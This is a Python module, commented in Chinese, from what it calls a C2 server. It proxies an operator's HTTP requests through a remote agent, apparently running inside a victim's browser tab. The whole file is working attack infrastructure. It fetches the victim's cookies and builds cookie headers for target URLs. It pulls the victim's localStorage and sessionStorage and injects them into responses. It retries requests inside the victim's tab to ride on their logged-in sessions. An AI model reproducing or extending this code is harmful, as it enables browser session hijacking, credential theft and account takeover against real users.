"""
同一会话允许多条 operator↔C2 WebSocket 并联：共享 in_q + worker 池，按「哪条连接发来的」回写哪条连接。
避免单连接上先收到「巨型 Agent 回包帧」阻塞 websockets 读线程，导致其它 rid 迟迟无法从 socket 读出而超时。
"""
from __future__ import annotations

import asyncio
import logging
from typing import Any, Dict, Optional, Tuple

from starlette.websockets import WebSocket, WebSocketDisconnect

from urllib.parse import urlparse

from services.operator_mitm_format import (
    normalize_operator_mitm_agent_response,
    is_html_response,
    extract_origin,
    inject_storage_into_response,
)
from services.operator_mitm_store import operator_mitm_store
from services.ws_hub import hub

logger = logging.getLogger(__name__)

# 与 agent MITM_PROXY_MAX_PARALLEL 同量级；Agent↔C2 已支持多条 WS，不足时 C2 排队
_WORKER_COUNT = 96
_IN_Q_MAX = 400

_lanes: Dict[str, "OperatorMitmLane"] = {}
_lanes_guard = asyncio.Lock()

# (websocket, per-connection send lock, payload dict)
QueueItem = Tuple[WebSocket, asyncio.Lock, Dict[str, Any]]


class OperatorMitmLane:
    def __init__(self, session_id: str, agent_id: str, in_tab: bool) -> None:
        self.session_id = session_id
        self.agent_id = agent_id
        self.in_tab = in_tab
        self.in_q: asyncio.Queue[Optional[QueueItem]] = asyncio.Queue(maxsize=_IN_Q_MAX)
        self.ref_count = 0
        self._workers: list[asyncio.Task] = []
        self._workers_started = False
        self._shutdown = False

    async def start_workers_if_needed(self) -> None:
        if self._workers_started:
            return
        self._workers_started = True
        for _ in range(_WORKER_COUNT):
            self._workers.append(asyncio.create_task(_lane_worker(self)))

    async def shutdown(self) -> None:
        if self._shutdown:
            return
        self._shutdown = True
        for t in self._workers:
            t.cancel()
        await asyncio.gather(*self._workers, return_exceptions=True)
        self._workers.clear()


async def attach_lane(session_id: str, agent_id: str, in_tab: bool) -> OperatorMitmLane:
    async with _lanes_guard:
        lane = _lanes.get(session_id)
        if lane is None:
            lane = OperatorMitmLane(session_id, agent_id, in_tab)
            _lanes[session_id] = lane
        lane.ref_count += 1
    await lane.start_workers_if_needed()
    return lane


async def detach_lane(session_id: str, lane: OperatorMitmLane) -> None:
    shutdown_lane = False
    async with _lanes_guard:
        lane.ref_count -= 1
        if lane.ref_count <= 0:
            _lanes.pop(session_id, None)
            shutdown_lane = True
    if shutdown_lane:
        await lane.shutdown()


async def run_operator_mitm_connection(
    websocket: WebSocket,
    *,
    session_id: str,
    agent_id: str,
    in_tab: bool,
) -> None:
    """单条 WebSocket：只负责收包入共享队列；回包由 worker 在对应连接上 send_json。"""
    lane = await attach_lane(session_id, agent_id, in_tab)
    conn_send_lock = asyncio.Lock()
    try:
        while True:
            data = await websocket.receive_json()
            await lane.in_q.put((websocket, conn_send_lock, data))
    except WebSocketDisconnect:
        pass
    except Exception as e:
        logger.warning("operator_mitm ws recv error: %s", e)
    finally:
        await detach_lane(session_id, lane)


async def _lane_worker(lane: OperatorMitmLane) -> None:
    while True:
        try:
            item = await lane.in_q.get()
        except asyncio.CancelledError:
            break
        if item is None:
            break
        ws, send_lock, data = item
        rid = str(data.get("rid") or "")
        op = str(data.get("op") or "").lower()
        if op != "fetch":
            normalized: Dict[str, Any] = {
                "ok": False,
                "rid": rid or data.get("rid"),
                "error": "unknown_op",
            }
            async with send_lock:
                try:
                    await ws.send_json(normalized)
                except Exception:
                    pass
            continue
        url = str(data.get("url") or "").strip()
        if not url or not url.lower().startswith(("http://", "https://")):
            async with send_lock:
                try:
                    await ws.send_json({"ok": False, "rid": rid, "error": "invalid_url"})
                except Exception:
                    pass
            continue
        method = str(data.get("method") or "GET").upper()
        headers = data.get("headers")
        if not isinstance(headers, dict):
            headers = {}
        body_b64 = str(data.get("body_b64") or "")
        max_b = data.get("max_response_bytes")
        try:
            max_rb = int(max_b) if max_b is not None else 64 * 1024 * 1024
        except (TypeError, ValueError):
            max_rb = 64 * 1024 * 1024
        max_rb = max(1024 * 1024, min(max_rb, 128 * 1024 * 1024))
        _in_tab = data.get("in_tab_context", lane.in_tab)
        _no_auto = data.get("operator_mitm_no_auto_tab", False)
        _allow_fb = data.get("allow_tab_fallback", True)
        envelope: Dict[str, Any] = {
            "method": method,
            "url": url,
            "headers": {str(k): str(v) for k, v in headers.items()},
            "body_b64": body_b64,
            "in_tab_context": _in_tab,
            "max_response_bytes": max_rb,
            "operator_mitm_no_auto_tab": _no_auto,
            "operator_mitm_existing_tab_fallback": True,
            "allow_tab_fallback": _allow_fb,
        }
        import time as _time
        _t0 = _time.monotonic()
        logger.info("[MITM] >>> %s %s (rid=%s)", method, url[:120], rid[:8])
        try:
            await operator_mitm_store.touch_throttled(lane.session_id)
            out = await hub.request_via_agent(lane.agent_id, envelope, timeout=60.0)
            _elapsed = _time.monotonic() - _t0
            normalized = normalize_operator_mitm_agent_response(out)
            normalized["rid"] = rid
            _status = normalized.get("status", "?")
            _err = normalized.get("error", "")
            _ok = normalized.get("ok", False)
            _body_len = len(normalized.get("body_b64", "") or "") + len(normalized.get("body", "") or "")
            logger.info(
                "[MITM] <<< %s %s rid=%s ok=%s status=%s err=%s body=%dB %.1fs",
                method, url[:80], rid[:8], _ok, _status, _err[:60] if _err else "-",
                _body_len, _elapsed,
            )
            if not _ok and "invalid value for state" in str(_err).lower():
                try:
                    _intab_env = {
                        **envelope,
                        "in_tab_context": True,
                        "operator_mitm_no_auto_tab": False,
                        "allow_tab_fallback": True,
                    }
                    out2 = await hub.request_via_agent(lane.agent_id, _intab_env, timeout=60.0)
                    _n2 = normalize_operator_mitm_agent_response(out2)
                    if _n2.get("ok"):
                        normalized = _n2
                        normalized["rid"] = rid
                        _ok = True
                        _status = normalized.get("status", "?")
                        _err = ""
                        _body_len = len(normalized.get("body_b64", "") or "") + len(normalized.get("body", "") or "")
                        _elapsed = _time.monotonic() - _t0
                        logger.info(
                            "[MITM] <<< %s %s rid=%s INTAB_RETRY ok=%s status=%s body=%dB %.1fs",
                            method, url[:60], rid[:8], _ok, _status, _body_len, _elapsed,
                        )
                except Exception as _ir_err:
                    logger.debug("[MITM] intab retry skip: %s", _ir_err)
            if not _ok and "invalid value for state" in str(normalized.get("error", "")).lower():
                _agent_ck = str(out.get("_cookies", "")).strip() if isinstance(out, dict) else ""
                if not _agent_ck:
                    try:
                        _ck_resp = await hub.request_cookies_from_agent(lane.agent_id, timeout=6.0)
                        if _ck_resp.get("success") and _ck_resp.get("cookies"):
                            _agent_ck = _build_cookie_header_for_url(_ck_resp["cookies"], url)
                    except Exception as _ck_err:
                        logger.debug("[MITM] cookie fetch skip: %s", _ck_err)
                if _agent_ck:
                    normalized["_cookies"] = _agent_ck
                    logger.info("[MITM] COOKIE_FORWARD %s cookies=%dB", url[:60], len(_agent_ck))
            if _ok and method == "GET" and is_html_response(normalized):
                try:
                    _origin = extract_origin(url)
                    if _origin:
                        _st = await hub.request_storage_from_agent(
                            lane.agent_id, origin_url=_origin, timeout=8.0,
                        )
                        if _st.get("success") and _st.get("storage"):
                            _prev_len = _body_len
                            normalized = inject_storage_into_response(normalized, _st["storage"])
                            normalized["rid"] = rid
                            _new_len = len(normalized.get("body_b64", "") or "")
                            _ls_n = len((_st["storage"].get("localStorage") or {}))
                            _ss_n = len((_st["storage"].get("sessionStorage") or {}))
                            if _new_len > _prev_len:
                                logger.info(
                                    "[MITM] STORAGE_INJECT %s ls_keys=%d ss_keys=%d +%dB",
                                    url[:60], _ls_n, _ss_n, _new_len - _prev_len,
                                )
                except Exception as _si_err:
                    logger.debug("[MITM] storage inject skip: %s", _si_err)
        except Exception as ex:
            _elapsed = _time.monotonic() - _t0
            logger.warning(
                "[MITM] !!! %s %s rid=%s EXCEPTION %.1fs: %s",
                method, url[:80], rid[:8], _elapsed, ex,
            )
            normalized = {
                "ok": False,
                "rid": rid,
                "status": 0,
                "headers": [],
                "body": "",
                "body_b64": "",
                "error": "upstream_error",
            }
        async with send_lock:
            try:
                await ws.send_json(normalized)
            except Exception:
                pass


def _build_cookie_header_for_url(cookies: list, target_url: str) -> str:
    try:
        p = urlparse(target_url)
        host = (p.hostname or "").lower()
        path = p.path or "/"
        is_secure = p.scheme == "https"
    except Exception:
        return ""
    parts: list[str] = []
    for c in cookies:
        if not isinstance(c, dict):
            continue
        domain = str(c.get("domain", "")).lower().lstrip(".")
        c_path = str(c.get("path", "/"))
        c_name = str(c.get("name", ""))
        c_value = str(c.get("value", ""))
        if not domain or not c_name:
            continue
        if host != domain and not host.endswith("." + domain):
            continue
        if not path.startswith(c_path):
            continue
        if c.get("secure") and not is_secure:
            continue
        parts.append(f"{c_name}={c_value}")
    return "; ".join(parts)
